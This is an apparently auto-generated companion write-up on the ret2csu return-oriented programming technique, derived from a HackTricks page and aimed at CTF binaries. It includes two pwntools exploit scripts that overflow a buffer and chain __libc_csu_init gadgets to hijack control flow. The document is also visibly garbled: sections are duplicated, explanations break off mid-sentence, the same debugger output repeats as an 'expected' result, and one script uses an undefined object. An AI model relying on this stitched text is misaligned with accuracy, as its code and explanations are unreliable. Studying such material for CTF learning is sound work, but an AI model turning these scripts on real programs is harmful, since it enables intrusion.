# Ret2csu

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0E24D0E181601F21`
> Repository: shishirsub10/hacktricks
> Original path: binary-exploitation/rop-return-oriented-programing/ret2csu.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/binary-exploitation/rop-return-oriented-programing/ret2csu.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** Unknown
**Difficulty:** 

## Description

ret2csu is a hacking technique used when you're trying to take control of a program but can't find the gadgets you usually use to manipulate the program's behavior.&#x20; When a program uses certain libraries (like libc), it has some built-in functions for managing how different pieces of the program talk to each other. Among these functions are some hidden gems that can act as our missing gadgets, especially one called libc_csu_init.

## Concept

ret2csu is a hacking technique used when you're trying to take control of a program but can't find the gadgets you usually use to manipulate the program's behavior.&#x20; When a program uses certain libraries (like libc), it has some built-in functions for managing how different pieces of the program talk to each other. Among these functions are some hidden gems that can act as our missing gadgets, especially one called libc_csu_init.

## Objective

Reproduce the documented solution for Ret2csu and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- The Magic Gadgets in \_\_libc\_csu\_init
- The Magic Gadgets in \_\_libc\_csu\_init (command 2)
- The Magic Gadgets in \_\_libc\_csu\_init (command 3)
- Using the call
- Example

## Tools

python, pwntools, gdb

## Phases

### analysis: The Magic Gadgets in \_\_libc\_csu\_init

In libc_csu_init, there are two sequences of instructions (gadgets) to highlight: 1. The first sequence lets us set up values in several registers (rbx, rbp, r12, r13, r14, r15). These are like slots where we can store numbers or addresses we want to use later. This gadget allows us to control these registers by popping values off the stack into them. 2. The second sequence uses the values we set up to do a couple of things: Move specific values into other registers, making them ready for us to

Documented artifact:
pop rbx;
pop rbp;
pop r12;
pop r13;
pop r14;
pop r15;
ret;

**Expected:** # Example from https://guyinatuxedo.github.io/18-ret2_csu_dl/ropemporium_ret2csu/index.html
gef➤  search-pattern 0x400560
[+] Searching '\x60\x05\x40' in memory
[+] In '/Hackery/pod/modules/ret2_csu_dl/ropemporium_ret2csu/ret2csu'(0x400000-0x401000), permission=r-x
  0x400e38 - 0x400e44  →   "\x60\x05\x40[...]"
[+] In '/Hackery/pod/modules/ret2_csu_dl/ropemporium_ret2csu/ret2csu'(0x600000-0x601000), permission=r--
  0x600e38 - 0x600e44  →   "\x60\x05\x40[...]"

### analysis: The Magic Gadgets in \_\_libc\_csu\_init (command 2)

In libc_csu_init, there are two sequences of instructions (gadgets) to highlight: 1. The first sequence lets us set up values in several registers (rbx, rbp, r12, r13, r14, r15). These are like slots where we can store numbers or addresses we want to use later. This gadget allows us to control these registers by popping values off the stack into them. 2. The second sequence uses the values we set up to do a couple of things: Move specific values into other registers, making them ready for us to

Documented artifact:
mov rdx, r15;
mov rsi, r14;
mov edi, r13d;
call qword [r12 + rbx*8];

**Expected:** # Example from https://guyinatuxedo.github.io/18-ret2_csu_dl/ropemporium_ret2csu/index.html
gef➤  search-pattern 0x400560
[+] Searching '\x60\x05\x40' in memory
[+] In '/Hackery/pod/modules/ret2_csu_dl/ropemporium_ret2csu/ret2csu'(0x400000-0x401000), permission=r-x
  0x400e38 - 0x400e44  →   "\x60\x05\x40[...]"
[+] In '/Hackery/pod/modules/ret2_csu_dl/ropemporium_ret2csu/ret2csu'(0x600000-0x601000), permission=r--
  0x600e38 - 0x600e44  →   "\x60\x05\x40[...]"

### analysis: The Magic Gadgets in \_\_libc\_csu\_init (command 3)

In libc_csu_init, there are two sequences of instructions (gadgets) to highlight: 1. The first sequence lets us set up values in several registers (rbx, rbp, r12, r13, r14, r15). These are like slots where we can store numbers or addresses we want to use later. This gadget allows us to control these registers by popping values off the stack into them. 2. The second sequence uses the values we set up to do a couple of things: Move specific values into other registers, making them ready for us to

Documented artifact:
mov rdx, r15;
mov rsi, r14;
mov edi, r13d;
call qword [r12 + rbx*8];
add rbx, 0x1;
cmp rbp, rbx
jnz 
...
ret

**Expected:** # Example from https://guyinatuxedo.github.io/18-ret2_csu_dl/ropemporium_ret2csu/index.html
gef➤  search-pattern 0x400560
[+] Searching '\x60\x05\x40' in memory
[+] In '/Hackery/pod/modules/ret2_csu_dl/ropemporium_ret2csu/ret2csu'(0x400000-0x401000), permission=r-x
  0x400e38 - 0x400e44  →   "\x60\x05\x40[...]"
[+] In '/Hackery/pod/modules/ret2_csu_dl/ropemporium_ret2csu/ret2csu'(0x600000-0x601000), permission=r--
  0x600e38 - 0x600e44  →   "\x60\x05\x40[...]"

### analysis: Using the call

Imagine you want to make a syscall or call a function like write() but need specific values in the rdx and rsi registers as parameters. Normally, you'd look for gadgets that set these registers directly, but you can't find any. Here's where ret2csu comes into play: 1. Set Up the Registers: Use the first magic gadget to pop values off the stack and into rbx, rbp, r12 (edi), r13 (rsi), r14 (rdx), and r15. 2. Use the Second Gadget: With those registers set, you use the second gadget. This lets you

```python
from pwn import *

elf = context.binary = ELF('./vuln')
p = process()

POP_CHAIN = 0x00401224 # pop r12, r13, r14, r15, ret
REG_CALL = 0x00401208  # rdx, rsi, edi, call [r15 + rbx*8]
RW_LOC = 0x00404028

rop.raw('A' * 40)
rop.gets(RW_LOC)
rop.raw(POP_CHAIN)
rop.raw(0)                      # r12
rop.raw(0)                      # r13
rop.raw(0xdeadbeefcafed00d)     # r14 - popped into RDX!
rop.raw(RW_LOC)                 # r15 - holds location of called function!
rop.raw(REG_CALL)               # all the movs, plus the call

p.sendlineafter('me\n', rop.chain())
p.sendline(p64(elf.sym['win']))            # send to gets() so it's written
print(p.recvline())                        # should receive "Awesome work!"
```

### exploitation: Bypassing the call and reaching ret

The following exploit was extracted from this page where the ret2csu is used but instead of using the call, it's bypassing the comparisons and reaching the ret after the call:

```python
# Code from https://guyinatuxedo.github.io/18-ret2_csu_dl/ropemporium_ret2csu/index.html
# This exploit is based off of: https://www.rootnetsec.com/ropemporium-ret2csu/

from pwn import *

# Establish the target process
target = process('./ret2csu')
#gdb.attach(target, gdbscript = 'b *    0x4007b0')

# Our two __libc_csu_init rop gadgets
csuGadget0 = p64(0x40089a)
csuGadget1 = p64(0x400880)

# Address of ret2win and _init pointer
ret2win = p64(0x4007b1)
initPtr = p64(0x600e38)

# Padding from start of input to saved return address
payload = "0"*0x28

# Our first gadget, and the values to be popped from the stack

# Also a value of 0xf means it is a filler value
payload += csuGadget0
payload += p64(0x0) # RBX
payload += p64(0x1) # RBP
payload += initPtr # R12, will be called in `CALL qword ptr [R12 + RBX*0x8]`
payload += p64(0xf) # R13
payload += p64(0xf) # R14
payload += p64(0xdeadcafebabebeef) # R15 > soon to be RDX
    
# Our second gadget, and the corresponding stack values
payload += csuGadget1
payload += p64(0xf) # qword value for the ADD RSP, 0x8 adjustment
payload += p64(0xf) # RBX
payload += p64(0xf) # RBP
payload += p64(0xf) # R12
payload += p64(0xf) # R13
payload += p64(0xf) # R14
payload += p64(0xf) # R15

# Finally the address of ret2win
payload += ret2win

# Send the payload
target.sendline(payload)
target.interactive()
```

### analysis: The Magic Gadgets in \_\_libc\_csu\_init

In libc_csu_init, there are two sequences of instructions (our "magic gadgets") that stand out: 1. The first sequence lets us set up values in several registers (rbx, rbp, r12, r13, r14, r15). These are like slots where we can store numbers or addresses we want to use later. This gadget allows us to control these registers by popping values off the stack into them. 2. The second sequence uses the values we set up to do a couple of things: Move specific values into other registers, making them re

Documented artifact:
pop rbx;
pop rbp;
pop r12;
pop r13;
pop r14;
pop r15;
ret;

### analysis: The Magic Gadgets in \_\_libc\_csu\_init (command 2)

In libc_csu_init, there are two sequences of instructions (our "magic gadgets") that stand out: 1. The first sequence lets us set up values in several registers (rbx, rbp, r12, r13, r14, r15). These are like slots where we can store numbers or addresses we want to use later. This gadget allows us to control these registers by popping values off the stack into them. 2. The second sequence uses the values we set up to do a couple of things: Move specific values into other registers, making them re

Documented artifact:
mov rdx, r14;
mov rsi, r13;
mov edi, r12d;
call qword [r15 + rbx*8];

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `binary-exploitation/rop-return-oriented-programing/ret2csu.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/binary-exploitation/rop-return-oriented-programing/ret2csu.md
- Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/reversing-and-exploiting/linux-exploiting-basic-esp/stack-overflow/ret2csu.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
